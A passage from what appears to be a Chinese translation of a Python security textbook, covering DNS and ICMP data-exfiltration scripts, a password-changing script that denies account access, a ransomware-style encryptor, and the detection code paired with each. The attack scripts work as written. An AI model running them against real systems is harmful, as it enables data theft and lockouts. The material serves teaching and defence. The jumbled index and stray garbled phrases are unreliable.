        if x.haslayer(UDP):

            if not x[UDP].dport == port:

                return

        elif x.haslayer(TCP):

            if not x[TCP].dport == port:

                return

        domain = x[DNS].qd.qname

        ind = domain.index(bytes(".","utf-8"))

        data = domain[:ind]

        padnum = (4-(len(data)%4))%4

        data += bytes("="*padnum,"utf-8")

        try:

            decoded = b64decode(data).decode("utf-8")

            print("Received: %s"%decoded)

            if decoded == "R":

                sendResponse(x,"10.0.0.2")

                print("End transmission")

                print(extracted)

                extracted = ""

            else:

                extracted += decoded

                sendResponse(x,"10.0.0.1")

        except Exception as e:

            print(e)

            sendResponse(x,"10.0.0.0")

sniff(prn=extractData)
```

代码示例 `DNSExfiltrationServer.py` 旨在实现这些目标。它使用 scapy 的 `sniff` 函数监听流量，并将其发送到 `extractData` 函数进行处理。

服务器当前配置为监听端口 `13337`，因此 `extractData` 检查嗅探到的流量是否为发送到该端口的 DNS 请求。如果是，则读取主机名，提取编码数据，并尝试对其进行解码。

在处理数据时，服务器会查找以下三种情况之一：

- **消息数据：** 任何非字母 `R` 的 Base64 编码数据都被视为正在外泄的数据的一部分。服务器通过将响应中的 IP 地址设置为 `10.0.0.1` 来确认收到此数据。

- **结束传输：** 客户端使用字母 `R` 表示传输结束。服务器以 IP 地址 `10.0.0.2` 进行确认。

- **无效数据：** 如果数据无法正常解码，这可能表示客户端的请求格式错误，或者来自执行外泄的恶意软件以外的其他人的请求。在这种情况下，服务器响应 `10.0.0.0`，这可以向客户端指示错误，或将其他用户重定向到不同的站点。

确定所需的 IP 地址后，服务器使用 scapy 构建适当的 DNS 响应数据包以匹配接收到的请求，并将其发送回客户端。

### 运行代码

此示例中的客户端和服务器代码必须在不同的系统上运行，因为 scapy 的 `sniff` 无法在环回适配器上工作。客户端代码中的 IP 地址应更改为服务器的地址。

更新 IP 地址后，首先运行服务器代码，使其绑定套接字并监听来自客户端的数据。然后，启动客户端代码以产生以下输出：

```
>python DNSExfiltrationClient.py

Transmitting This is data

b'VGhpcyBpcyBkYXRh'

Received successfully

Transmitting being exfil

b'IGJlaW5nIGV4Zmls'

Received successfully

Transmitting trated over

b'dHJhdGVkIG92ZXIg'

Received successfully

Transmitting DNS

b'RE5T'

Received successfully

Transmitting R

b'Ug=='

Acknowledged end transmission
```

此输出由五组三行组成。每行说明客户端正在传输一块数据，打印编码数据，然后打印服务器对该消息的响应。

客户端可能不会显示每条发送行的确认（甚至任何发送行的确认）。原因是 scapy 在计算机的网络堆栈之外工作，并且不绑定任何套接字。这意味着示例中的端口 `13337` 是关闭的，导致服务器在 scapy 发送适当响应之前回复 ICMP 端口不可达数据包。在 Linux 中，可以使用以下 iptables 命令禁用这些数据包：`iptables -I OUTPUT -p icmp --icmp-type destination-unreachable -j DROP`。

服务器应产生以下输出：

```
$ sudo python DNSExfiltrationServer.py slowed

Received: This is data

Received: being exfil

Received: trated over

Received: DNS

Received: R

End transmission

This is data being exfiltrated over DNS
```

此输出打印接收到的每行数据、何时收到结束传输消息（`R`），以及从客户端接收到的完整消息。

## 检测替代协议

前面的示例使用 DNS 进行数据外泄，因为它是相对常见的选择。对于防御者来说，基于 DNS 的外泄优势之一是主机名字段是 DNS 请求中放置数据的唯一合理位置，这使得检测相对容易。

### `DetectAlternativeProtocol.py`

```python
from scapy.all import *

from base64 import b64decode

from pandas import Series

from scipy.stats import entropy

def calcEntropy(data):

    s = Series(data)

    counts = s.value_counts()

    return entropy(counts)

threshold = 100

def testData(d):

    if calcEntropy(d) > threshold:

        return "encrypted"

    try:

        decoded = b64decode(d)

        return decoded

    except:

        return False

def processPacket(p):

    if p.haslayer(IP):

        src = p[IP].src

        dst = p[IP].dst

    else:

        return

    if p.haslayer(DNS):

        hostname = p[DNS].qd.qname.decode("utf-8")

        d = hostname.split(".")

        for v in d:

            res = testData(v)

            if res == "encrypted":

                print("Potential encrypted data in DNS packet %s->%s" % (src,dst))

            elif res:

                print("Extracted data %s from DNS packet %s->%s" % (res,src,dst))

sniff(prn=processPacket)
```

代码示例 `DetectAlternativeProtocol.py` 旨在分析 DNS 请求或响应中的主机名，以寻找潜在数据外泄的迹象。

它通过计算主机名中包含的数据的熵，以及判断其是否可能包含 Base64 编码数据来实现这一点。

### 检测嵌入数据

上一节中的 `DNSExfiltrationServer` 代码监控 DNS 流量并从中提取主机名信息。该代码与此代码的主要区别在于，服务器代码知道在哪里查找外泄数据以及数据的格式。

在不了解底层格式或数据的情况下识别外泄数据可能很困难。对于非混淆数据，可以使用字符串匹配搜索某些关键词。对于混淆数据，检测数据外泄的一种方法是寻找混淆的迹象，例如：

- **编码：** 编码算法（如 Base64 和 URL 编码）会生成具有某些特征的输出，Python 脚本可以搜索这些特征。例如，Base64 编码将限于特定的字符集，并且（如果不剥离填充）将始终是四个字符的倍数长度。

- **熵：** 熵是衡量数据中随机性数量的指标。正常主机名的熵相对较低，因为它们是单词。另一方面，加密数据的熵会更高，因为它更随机。

前面的代码示例实现了对这两种混淆方式的搜索。


 
它将主机名拆分为各个组成部分，并对每个部分进行高熵检测或 Base64 解码能力检测。如果某段数据触发了其中任一检测，就会将其打印出来。

## 第 12 章 ■ 数据渗出 191

### 运行代码

与之前一样，DNS 渗出客户端和服务器代码应在不同的机器上运行，而 `DetectAlternativeProtocol` 脚本可以在任一机器上运行。

运行这三个脚本（最后启动客户端）应该会产生类似以下的输出：

```
>python DetectAlternativeProtocol.py

Extracted data b'This is data' from DNS packet 192.168.50.209-
>3.220.15.
000
Extracted data b'This is data' from DNS packet 3.220.15.000-
>192.168.50.
209
Extracted data b' being exfil' from DNS packet 192.168.50.209-
>3.220.15.
000
Extracted data b' being exfil' from DNS packet 3.220.15.000-
>192.168.50.
209
Extracted data b'trated over ' from DNS packet 192.168.50.209-
>3.220.15.
000
Extracted data b'trated over ' from DNS packet 3.220.15.000-
>192.168.50.
209
Extracted data b'DNS' from DNS packet 192.168.50.209-
>3.220.15.000
Extracted data b'DNS' from DNS packet 3.220.15.000-
>192.168.50.209
```

如所示，`DetectAlternativeProtocol` 代码识别出了通过 DNS 传输的每一块数据，除了最后的 `R`（表示传输结束）。

每段数据出现两次的原因是，DNS 响应包含其所回答的查询，因此编码数据会同时出现在两个数据包中。

## 非应用层协议

OSI 模型通常被用作可视化网络协议栈的工具。

OSI 模型定义了七个层次：

- 应用层
- 表示层
- 会话层
- 传输层
- 网络层
- 数据链路层
- 物理层

虽然 OSI 模型并不能完美地映射到数据包的层次，但某些协议（如 TCP、UDP、HTTP 等）主要在特定层次上运行。

![Image 54](img/index-214_1.png)

**192**

**第 12 章** ■ **数据渗出**

一般来说，大多数数据传输发生在 OSI 模型的应用层（第 7 层），因为该层的设计目的就是支持数据传输。

然而，这并非必然。较低[*1]层协议（如 TCP、UDP、ICMP 等）具有承载数据的能力。在某些情况下，这是它们的主要功能，例如 TCP 和 UDP 数据包封装其他协议的方式。

非应用层协议承载数据的能力可以被利用于数据渗出。通过将数据嵌入到这些较低层次的协议中，可能可以规避专注于 OSI 模型较高层次的防御措施。

### 通过非应用层协议进行数据渗出

一些低层协议（如 TCP 和 UDP）的设计目的就是承载数据。而另一些协议（如 ICMP）则不是。ICMP 被设计为错误消息协议，而非数据传输协议。但这并不意味着 ICMP 不能承载数据。ICMP 数据包可以具有有效载荷，可用于数据渗出。然而，由于大多数 ICMP 数据包中的有效载荷都是异常的，它们可能更容易被发现。

图 12.2 展示了 Wireshark 中的一个 ICMP 数据包示例。

**图 12.2：** ICMP 数据包

ICMP 数据包中的类型和代码字段旨在说明其用途并携带错误信息。例如，ICMP 类型 3 代码 3 的数据包表示某个数据包尝试访问的目标端口不可达。

**第 12 章** ■ **数据渗出 193**

ICMP 数据包中的代码字段可以包含单个字节。这可以被用作数据渗出的极低带宽通道。

#### 非应用层客户端

与前面的示例不同，这个数据渗出代码是单向的。客户端向服务器发送数据，但不接收任何确认。因此，数据丢失、数据包乱序等情况的概率更高。

**NonApplicationClient.py**

```python
from scapy.all import *

def transmit(message, host):
    for m in message:
        packet = IP(dst=host)/ICMP(code = ord(m))
        send(packet)

host = ""
message = "Hello"
transmit(message,host)
```

代码示例 `NonApplicationClient.py` 实现了一个使用 ICMP 代码字段的数据渗出客户端。使用 scapy 可以轻松构建适当的数据包，因为所有其他字段值都会自动生成。

#### 非应用层服务器

连接的服务器端也相当简单。其作用是读取每个 ICMP 数据包中包含的代码值，并将其打印到终端。

**NonApplicationServer.py**

```python
from scapy.all import *

def printData(x):
    d = chr(x[ICMP].code)
    print(d,end="",flush=True)

sniff(filter="icmp", prn=printData)
```

代码示例 `NonApplicationServer.py` 展示了这一点。使用 scapy 的 `sniff` 函数，可以通过将过滤器设置为 `icmp` 来监控 ICMP 数据包的流量。匹配的数据包会提取其代码字段的值，使用 `chr` 转换为字符，并打印到终端。

![Image 55](img/index-216_1.png)

**194**

**第 12 章** ■ **数据渗出**

在调用 `print` 命令时，使用了 `end` 和 `flush` 参数。

将 `end` 设置为 `""` 告诉 `print` 不要在语句末尾包含换行符，而将 `flush` 设置为 `True` 则指示 `print` 立即打印输出，不进行缓冲。

### 运行代码

与前面的示例一样，客户端和服务器代码设计为在不同的系统上运行。在客户端更新 `ip` 的值后，先运行服务器代码，然后运行客户端代码。

客户端代码应该产生以下输出：

```
>python NonApplicationClient.py

.
Sent 1 packets.
.
Sent 1 packets.
.
Sent 1 packets.
.
Sent 1 packets.
.
Sent 1 packets.
```

在 `transmit` 中调用 `send` 时，没有包含 `verbose` 参数，因此使用其默认值。结果，客户端代码记录了它发送的五个数据包（`Hello` 中的每个字母各一个）。

服务器代码应该显示以下结果：

```
> sudo python NonApplicationServer.py

HHeelllloo
```

请注意，消息 `Hello` 中的每个字母在服务器输出中都是重复的。图 12.3 展示了运行代码时的 Wireshark 流量捕获。

**图 12.3：** 非应用层服务器输出

**第 12 章** ■ **数据渗出 195**

图像显示了来自客户端的请求和服务器的回复，尽管服务器代码并未发送任何回复。原因在于 scapy 的默认类型值为 8，即 ping 请求。

当服务器收到 ping 请求时，它会回复该 ping。在嗅探流量时，服务器同时看到请求和回复，并从两者中提取代码字段，导致了重复。

## 检测非应用层渗出

上一节的代码创建了一个非常低带宽的数据渗出通道。通过该通道发送任何数量的数据都会产生大量的 ICMP 数据包，这可能足以引起更仔细的检查。

由于 ICMP 数据包非常简单，其中没有太多地方可以隐藏数据。这使得毒这使得无需事先了解其工作原理，就有可能检测到基于 ICMP 的数据渗出通道。

**DetectNonApplicationProtocol.py**

```python
from scapy.all import *

# Based on
# https://www.iana.org/assignments/icmp-parameters/icmp-parameters.xhtml
typecode = {
    0: [0],
    3: [x for x in range(16)],
    5: [x for x in range(4)],
    8: [0],
    9: [0,16],
    10: [0],
    11: [0,1],
    12: [0,1,2],
    13: [0],
    14: [0],
    40: [x for x in range(6)],
    41: [],
    42: [0],
    43: [x for x in range(5)],
    253: [],
    254: []
}

def testICMP(p):
    t = p[ICMP].type
    c = p[ICMP].code
    if t in typecode:
```

*续*

**196**

**第 12 章** ■ **数据渗出**

*(续)*

```python
        if not c in typecode[t]:
            print("Anomalous code detected %x/%s" % (t,chr(t)))
    else:
        print("Anomalous type detected %x/%s" % (t,chr(t)))

def processPacket(p):
    if p.haslayer(ICMP):
        testICMP(p)

sniff(prn=processPacket)
```

除非数据嵌入在 ICMP 有效载荷中，否则它很可能位于类型和/


 
或代码字段。代码示例 `DetectNonApplicationProtocol.py` 会检查这些字段中的异常数据。

### 识别异常的类型和代码值

ICMP 的类型和代码字段各占一个字节，因此它们各自可以容纳 256 个可能的值。然而，这些值中的绝大多数都是不合法的。

有效的类型编号通常小于 14，尽管某些较大的值用于实验目的。其余所有的类型值都是保留的、已弃用的或未分配的。

有效的代码值限制更为严格。代码值被分配给特定的类型，而且大多数类型只允许代码为 0。七个具有非零代码的类型中，除了类型 3（有 16 个）之外，其他所有类型的有效代码都少于六个。

对类型和代码值的这些限制使得判断这些字段是否被用于数据外泄变得容易。代码中的 `typecode` 字典存储了有效的组合。如果检测到具有无效类型或代码的 ICMP 数据包，该值会以十六进制和字符两种形式打印出来。

### 运行代码

`DetectNonApplicationProtocol` 脚本可以在客户端、服务器或将网卡设置为监控模式的系统上运行。运行代码应该会产生以下输出：

> python `DetectNonApplicationProtocol.py`
>
> Anomalous code detected 48/H
>
> Anomalous code detected 65/e
>
> Anomalous code detected 6c/l
>
> Anomalous code detected 6c/l
>
> Anomalous code detected 6f/o
>
> Anomalous code detected 48/H
>
> Anomalous code detected 65/e
>
> Anomalous code detected 6c/l
>
> Anomalous code detected 6c/l
>
> Anomalous code detected 6f/o

与服务器一样，这段代码会看到 ICMP 请求和回复数据包。因此，正在传输的整条消息会在客户端的请求和服务器的回复中都被重复。

## 小结

在本章中，我们探讨了如何使用 Python 来支持数据外泄。第一个代码示例演示了非标准协议（如 DNS）如何被用于数据外泄，以及如何检测这种情况。

本章的其余部分研究了使用非应用层协议进行数据外泄。使用 Python，我们实现了一个基于 ICMP 的低带宽数据外泄通道，并根据其对非标准类型和代码值的使用进行了检测。

## 建议练习

1. 编辑 DNS 外泄代码，允许数据包并行发送、乱序发送或重新发送，方法是使用响应中的 IP 地址来确认特定的数据包。
2. 调整 `DetectAlternativeProtocol` 中的熵阈值，以识别加密数据。
3. 通过不同的非应用层协议（如 TCP 或 UDP）实现数据外泄。
4. 修改 `NonApplicationServer.py`，消除因同时读取 ping 请求和响应而导致的重复字母。
5. 扩展 `DetectNonApplicationProtocol`，以检测上一个练习中的数据外泄。

---

# 第 13 章：实现影响

某些网络攻击活动永远不会达到ры达到这个阶段。如果攻击的目标是获取敏感且有价

 
 `DataEncryption`中的实际加密代码可能看起来很熟悉，因为它在我们探索加密命令与控制通道时也出现过。当时，我们将数据分块进行单独加密和处理，但`encrypt`和`decrypt`函数也可以接受并一次性处理整个明文/密文。

### 运行代码

`DataEncryption`脚本旨在加密同一目录下`Documents`文件夹中的`.docx`文件。运行代码会产生以下输出：

```
>python DataEncryption.py

Enter decryption code:
```

运行代码后，查看`Documents`目录中包含的文件。

该目录应包含一个名为`Resume.docx.encrypted`的文件，其中包含乱码。

此时，程序会提示输入解密代码。这类似于勒索软件的运作方式，要求提供支付赎金后给出的解密密钥。

程序的密码是`Decrypt files`。在提示符中输入此密码后，再次查看`Documents`目录中的文件。原始的`Resume.docx`应该已被恢复并可读取。

## 检测文件加密

使用数据加密进行破坏的恶意软件（即勒索软件和擦除器）的行为与正常程序不同。这些恶意软件的一些典型特征包括：

- **数据加密：** 勒索软件和擦除器都旨在通过加密使数据无法访问。文件加密过程可用于检测勒索软件或擦除器恶意软件。
- **文件访问：** 勒索软件和擦除器需要读取和写入文件作为加密过程的一部分。加密整个文件系统需要访问大量文件。

这些行为可用于在打开勒索信之前检测系统上数据加密恶意软件的存在。然而，要有效地做到这一点，需要深度访问系统或进行实时轮询。

例如，可以通过监控加密库的使用情况或持续监控进程的打开文件句柄来检测勒索软件。挂钩 API 可能很复杂，而且除非文件很大，否则用打开的文件句柄捕获我们的示例代码的可能性很小，因为它只在需要时才打开句柄。

### CheckFileEntropies.py

```python
from pandas import Series

from scipy.stats import entropy

from pathlib import Path

def calcEntropy(data):

s = Series(data)

counts = s.value_counts()

return entropy(counts)

def calcFileEntropy(filename):

with open(filename,"rb") as f:

b = list(f.read())

fileLen = len(b)

e = calcEntropy(b)

return e

def getFiles(directory,ext):

paths = list(Path(directory).rglob("*"+ext+"*")) return paths

threshold = 0

def checkFiles(directory,ext):

files = getFiles(directory,ext)

for f in files:

entropy = calcFileEntropy(f)

if entropy > threshold:

print("%s is potentially encrypted (entropy %f)" %

(f,entropy))

directory = "Documents"

ext = ".docx"

checkFiles(directory,ext)
```

代码示例`CheckFileEntropies.py`采用启发式方法来检测系统上数据加密恶意软件的存在。执行时，它会计算目录中文件的熵，将这些值与阈值（当前设置为`0`）进行比较，并在超过阈值时报告。

### 查找感兴趣的文件

在上一节中，我们讨论了为什么勒索软件只会加密某些类型的文件以保持系统稳定。该示例代码查找具有特定扩展名的文件，然后对其进行加密。

理想情况下，我们也希望只检查感兴趣的文件，但查找`.docx`文件在这里行不通。我们的示例代码（像大多数勒索软件一样）会在加密文件时附加一个新的扩展名。加密后的文件`Resume.docx.encrypted`不会出现在对`.docx`扩展名文件的搜索中。

此代码示例中的`findFiles`函数已对此进行了修改。

该代码查找包含字符串`.docx`的文件名，但前后可以有可变文本。这将匹配`Resume.docx.encrypted`，而无需我们知道勒索软件会向其加密文件添加`.encrypted`扩展名。

这个正则表达式可能会导致一些误报，但这对于文件加密代码来说不那么重要。意外计算一些额外文件的熵不会破坏系统。

### 计算文件熵

在确定符合我们标准的文件后，我们需要计算它们的熵。

`checkEntropy`函数在之前的代码示例中出现过，但我们需要将文件转换为它可以处理的字节列表。

使用参数`"rb"`对文件调用`open`函数会告诉它将文件解释为二进制文件而非文本文件。将其转换为列表可以为我们提供一个可以传递给`Series`的变量。`Series`的内置值计数函数统计每个字节值的出现次数，然后`scipy.stats`可以计算熵。

### 运行代码

`CheckFileEntropies`提供了文件熵的快照。为了进行比较，请尝试在运行`DataEncryption.py`之前和之后运行它。

在`Resume.docx`未加密的情况下运行代码应产生以下输出：

```
>python CheckFileEntropies.py

Documents\Resume.docx is potentially encrypted (entropy 4.955858)
```

现在，在另一个终端窗口中运行`DataEncryption`。在不输入密码（这会解密文件）的情况下，再次运行`CheckFileEntropies`以产生以下结果：

```
>python CheckFileEntropies.py

Documents\Resume.docx.encrypted is potentially encrypted

(entropy 5.534059)
```

请注意，由于加密，文件的熵增加了。Microsoft Office 文件一开始就有相对较高的熵，因为它们包含大量非文本内容。此外，简历中的实际文本相当短。

尽管如此，加密前后的熵变化是明显的。

这个`CheckFileEntropies`脚本有几个局限性，比如它只能在加密后提供检测、容易产生误报，并且无法识别相关的恶意进程。然而，它确实提供了一个快速检查，可以帮助识别加密文件。

## 移除账户访问权限

Windows 和 Linux 操作系统都建立在以账户为中心的模型上。用户、应用程序、文件等都被分配给具有相关权限集的特定账户。

在此模型下，对账户的访问对于使用计算机至关重要。移除对用户账户的访问权限可能对个人或企业产生重大影响。

### 移除对用户账户的访问权限

可以通过几种不同的方式移除对用户账户的访问权限，且持久性程度各不相同。在一个极端，可以彻底删除用户账户及其所有相关文件、程序等。虽然如果攻击的最终目标是破坏或中断，这是一个选项，但它无法提供利用账户访问权限进行勒索或将攻击变现的机会。

更改账户密码是一个更简单且可能更快的替代方案。

如果没有账户具有必要的权限（`Administrator`/`superuser`）来更改密码，更改后的密码可能与删除账户具有相同的效果，但在需要时提供了撤销更改的选项。

### AccountAccessRemoval.py

```python
import os,platform

def setWindowsPassword(username,password):

from win32com import adsi

ads_obj = adsi.ADsGetObject("WinNT://localhost/%s,user"%username) ads_obj.Getinfo()

ads_obj.SetPassword(password)

def setLinuxPassword(username,password):

os.system('echo %s:%s | chpasswd' % (username,password))

def changeCriteria(username):
```


 
 ```python
if username in ["testuser","user1"]:
    return True
else:
    return False

if platform.system() == "Windows":
    import wmi
    w = wmi.WMI()
    for user in w.Win32_UserAccount():
        username = user.Name
        if changeCriteria(username):
            print("Changing password: %s"%username)
            setWindowsPassword(username,"newpass")
else:
    import pwd
    for p in pwd.getpwall():
        if p.pw_uid == 0 or p.pw_uid > 1000:
            username = p.pw_name
            if changeCriteria(username):
                print("Changing password: %s"%username)
                setLinuxPassword(username,"newpass")
```

代码示例 `AccountAccessRemoval.py` 采用这种方法来移除账户访问权限。在 Windows 和 Linux 操作系统上，具有特权（管理员/超级用户）的攻击者可以更改指定账户的密码。

### 更改 Windows 密码

在 Windows 上，Windows 管理规范（WMI）提供了遍历系统用户账户列表的能力。在 Python 中，这可以通过使用 `wmi.WMI` 的实例调用 `Win32_UserAccount` 函数来实现。

主函数从每个账户对象中提取用户名，并将其发送到 `changeCriteria` 函数进行评估。在这种情况下，用户名为 `testuser` 或 `user1` 的账户将被更改密码。

实际的密码更改使用 `win32com.adsi` 完成。这代表 Active Directory 服务接口（ADSI）组件对象模型（COM）接口。ADSI 用于在网络级别管理目录服务，其中包括用户管理。

命令 `adsi.ADsGetObject("WinNT://localhost/%s,user"%username)` 将返回指定用户账户的对象。该对象包含一个 `SetPassword` 函数，允许管理员设置指定账户的密码。

### 更改 Linux 密码

该代码的 Linux 版本旨在使用 Linux 的内置功能实现相同的功能。它不使用 WMI 来枚举用户账户，而是使用 Python 的 `pwd` 库。

`pwd` 模块允许访问 Unix 用户账户和密码数据库。其 `getpwall` 函数允许遍历系统上的所有账户。

在 Linux 中，root 用户的用户 ID 为 0，所有用户账户的用户 ID 都大于 1000。如果账户的用户 ID 符合这些条件，其名称将被发送到 `changeCriteria`。

具有指定名称的账户将被发送到 `setLinuxPassword`，该函数使用 `os.system` 调用 `chpasswd` 实用程序。此实用程序期望用户输入 `username:password` 来更改用户名账户的密码。

此信息通过将 `echo` 的结果管道传输给 `chpasswd` 来发送。

### 运行代码

更改用户密码需要提升的权限。此代码必须在 Windows 的管理员命令提示符中运行，或在 Linux 中使用超级用户权限运行。

如果在系统上存在名为 `testuser` 的账户，在 Windows 中运行代码应产生类似于以下的结果：

```
>python AccountAccessRemoval.py
Changing password: testuser
```

如图所示，程序成功更改了用户密码，因为管理员账户可以更改任何账户密码。

在具有超级用户权限和 `testuser` 账户的 Linux 系统上运行代码会产生几乎相同的输出，如下所示：

```
> sudo python AccountAccessRemoval.py
Changing password: testuser
```

如果系统上没有其他管理员级别的账户，更改用户密码可能是拒绝账户访问的有效方法。如果系统启用了启动保护和磁盘加密，这可能会永久拒绝访问用户的文件，或者直到为新的密码提出赎金要求。

## 检测账户访问移除

上一节中的代码示例通过更改密码来拒绝账户访问。监控密码更改有助于检测这种情况；但是，由于合法的密码更改，这也可能产生误报。

**DetectPasswordChange.py**

```python
import datetime,platform, subprocess

def QueryEventLog(eventID):
    server = "localhost"
    logtype = "Security"
    flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ
    logs = []
    h = win32evtlog.OpenEventLog(server,logtype)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def checkWindowsPasswordChange():
    events = QueryEventLog(4724)
    for event in events:
        changed = event.StringInserts[0]
        changer = event.StringInserts[4]
        time = event.TimeGenerated
        print("Password of %s changed by %s at %s" % (changed,changer, time))

def compareDates(date1,date2):
    x = [int(x) for x in date1.split("/")]
    d1 = datetime.datetime(x[2],x[0],x[1])
    x = [int(x) for x in date2.split("/")]
    d2 = datetime.datetime(x[2],x[0],x[1])
    return d2 >= d1

threshold = "01/01/2021"

def checkLinuxPasswordChange():
    import pwd, grp
    for p in pwd.getpwall():
        user = p[0]
        results = subprocess.check_output(["passwd",user,"-S"]).decode("utf-8")
        date = results.split(" ")[2]
        if compareDates(threshold,date):
            print("Password of %s changed on %s"%(user,date))

if platform.system() == "Windows":
    import win32evtlog
    checkWindowsPasswordChange()
else:
    checkLinuxPasswordChange()
```

`DetectPasswordChange.py` 代码示例使用 Windows 和 Linux 的内置功能来检测每个系统上的密码更改。

### 在 Windows 中检测密码更改

在 Windows 中，密码更改是由 Windows 事件日志记录的事件。其事件 ID 为 `4724`，示例事件如图 13.2 所示。

图 13.2 显示 Windows 事件分为**主体**（Subject）和**目标**（Target）账户。主体执行了密码更改，目标是密码被更改的账户。

`QueryEventLog` 函数与之前的代码示例相同。在这种情况下，传递事件 ID `4724` 会产生包含三条有用信息的结果：

- `Changed`：密码被修改的账户的用户名（`StringInserts[0]`）
- `Changer`：进行更改的账户的用户名（`StringInserts[4]`）
- `Time`：密码更改发生的时间（`TimeGenerated`）

`checkWindowsPasswordChange` 函数从日志中提取这些数据，并将结果打印到控制台。

### 在 Linux 中检测密码更改

`checkLinuxPasswordChange` 采用不同的方法来识别已更改的密码。与 `AccountAccessRemoval` 代码类似，它使用 `pwd` 模块遍历每个用户账户。

使用 `-S` 标志调用 Linux `passwd` 实用程序将打印当前账户的状态信息。结果有七个字段，其中第一个是用户名，第三个是上次密码更改的日期。

每个用户账户都会有一个"上次更改"日期，因此代码使用阈值来确定密码更改是否值得关注。在这种情况下，阈值设置为 2021 年 1 月 1 日。

`compareDates` 函数使用 Python 的 `datetime` 模块来确定密码的上次更改日期是否在阈值日期之后。使用 `split`，每个格式为 `MM/DD/YYYY` 的日期被拆分为列表（月、日、年）。然后将这些值输入到 `datetime` 对象中，可以通过数学比较运算符（`>`、`<` 等）来比较日期。如果密码的更改时间比阈值日期更近，则此信息将打印到终端。

### 运行代码


 
与上一节一样，运行此代码需要提升的权限。在 Windows 中，这需要访问安全日志，而安全日志只能在管理员命令提示符中访问。以管理员身份运行代码会产生以下输出：

```
>python DetectPasswordChange.py

Password of testuser changed by hepos at 2021-
09-
30 09:18:25
```

如所示，在 Windows 上运行代码会显示密码更改的日期和时间，以及进行更改的账户。这些信息可能有助于追溯更改，找到可能发起更改的恶意软件。

在 Linux 上使用 sudo 运行代码会产生以下输出：

```
> sudo python DetectPasswordChange.py

Password of testuser changed on 09/30/2021
```

如所示，Linux 提供的密码更改详细信息不如 Windows 细致。显示的只有密码更改的日期，而不是时间或进行更改的账户。

## 小结

本章探讨了如何将 Python 代码应用于 MITRE ATT&CK 框架的"影响"战术。该战术侧重于对目标系统造成破坏或损害。

第一组代码示例研究了如何使用数据加密来造成破坏。攻击代码加密目标系统上的文件，防御代码则使用熵来识别可能已加密的文件。

本章其余部分讨论了使用密码更改来拒绝用户账户访问。示例 Python 代码更改用户密码，并在 Windows 和 Linux 系统上检测密码更改。

## 第 13 章 ■ 实现影响

## 建议练习

1. 修改 `DataEncryption`，使用线程并行加密多个文件。
2. 使用 `psutil` 模块识别对 `.docx` 扩展名文件具有打开句柄的进程。
3. 修改 Windows 的 `DetectPasswordChange` 代码，仅在主体账户远程登录时报告。

# 索引

## A

- `detecting`，98–102
- `access` 参数，61
- `detecting with PowerShell`，100–101
- `accessAdminShare` 函数，144
- `hiding files in`，96–98

账户访问移除技术，205–211

- `in Python`，97–98

AlternateDataStreams.py 文件，97

- `Account Discovery technique`，126–133

替代协议技术，184–191

- `AccountAccessRemoval.py` 文件，206

ACK 编号，8

- `antivirus`，禁用，90–93

Active Directory Service Interfaces (ADSI) Component Object Model (COM)，207

- `archive files`，搜索，165

主动扫描技术，2–9

- `audit events`，启用，71–73

add_answer 函数，16

- `audit logs`，监控，73–75

AddClipboardFormatListener 函数，161

- `authentication attempts`，检测，147–148

ADMIN$，144

- `Autorun`
  - `detecting processes`，36
  - `detecting scripts`，34–36
  - `enabling full access to`，143–144
  - `exploiting`，31–34
  - `executing commands on`，144
  - `finding scripts`，36
  - `exploiting`，142–145
  - `generating files`，33–34
  - `managing for defenders`，145–148

自动运行键值

- `about`，57–60
- `disabling antivirus`，90–93
- `identifying`，81
- `modifying with Python`，60–61

管理员账户，127–128，131–132

高级设置对话框，72

AES 加密算法，109，172

备用数据流 (ADS)

- `about`，96–97

AutorunDetection.py 文件，35

Autorun.inf 文件，33–34

AutorunSetup.py 文件，31–32

## B–D

### B

- `suggested exercises`，182

Base64 编码，117–118，181，190

- `commands`，在管理共享上执行，144

Berkeley Packet Filter (BPF) 语法，7

启动或登录自动启动执行技术，56–65

启动或登录初始化脚本技术，78–81

### C

- `compareData` 函数，211
- `converting Python scripts to Windows executables`，32–33

CozyCar，177

CreateDecoyContent BingoContent.py 文件，137–138

- `createFakeCookie` 函数，152

calcEntropy 函数，175

CreateFakeCookie.py 文件，151–152

- `calculating file entropies`，204–205

凭据访问战术

- `about`，105–106，123
- `catching signals`，95

changeCriteria 函数，207

ChangePath.py 文件，65–66

CheckAutorun 函数，36，63

- `Network Sniffing technique`，114–123

CheckFileEntropies.py 文件，203–204

- `suggested exercises`，123

checkLinuxPasswordChange 函数，210–211

- `Credentials from Password Stores technique`，106–114

cursor.fetchall 函数，109

CheckValidTask 函数，52

checkWindowsPasswordChange 函数，210

### D

- `data`
  - `clipboard`，159
  - `email`，162–164
  - `encrypting for impact`，200–202

Chrome (Google)

- `accessing master key`，108
- `monitoring passwords`，110–114
- `querying login data database`，108–109

数据发现，135，158–160

数据加密影响技术，200–205

ChromeDump.py 文件，106–107

- `clean` 参数，33

客户端

- `alternative protocol`，185–186
- `encrypted channel`，171–172
- `non-application layer`，193

DataEncryption.py 文件，200–201

datetime.now() 函数，49

- `data exfiltration`。参见 Exfiltration tactic
- `data streams`。参见 alternate data streams (ADS)


 
 ```
protocol tunneling, 177

deceptive responses, building, 8–9

Clipboard Data technique, 158–162

decoy antivirus processes, creating, 94–95

`CloseClipboard` function, 159

code, executing with WMI, 40–42

DecoyCredentials.py file, 120–121

Collection tactic

DecoyProcess.py file, 94

about, 157–158, 166

decrypt function, 173

Clipboard Data technique, 158–162

decrypting, 109, 202

Email Collection technique, 162–166

default accounts, finding, 20–24

suggested exercises, 166–167

defenders

Command and Control tactic

account monitoring for, 24–41

about, 169–170, 182

DNS exploration for, 13–17

Encrypted Channel technique, 170–176

managing admin shares for, 145–148

managing clipboard for, 160–162

Protocol Tunneling technique, 176–181

network scanning for, 6–9

Registry monitoring for, 62–65

scheduling tasks for, 50–53

suggested exercises, 139

Windows Path management for, 69–76

DNS lookup, 12–13

DNS requests, 15

WMI event monitoring for, 42–47

DNS response, 15–16

Defense Evasion tactic

DNS scan, 3, 5

about, 89–90, 102

DNSExfiltrationClient.py file, 185

Hide Artifacts technique, 95–102

DNSExfiltrationServer.py file, 186–187

Impair Defenses technique, 90–95

suggested exercises, 103

DNSExploration.py file, 10–11

destination IP address, 4,5

DNSRequest function, 12

destination port, 4

DNSScan function, 5–6

DetectAdminLogin.py file, 131–132

do_GET function, 178

DetectADS.py file, 99

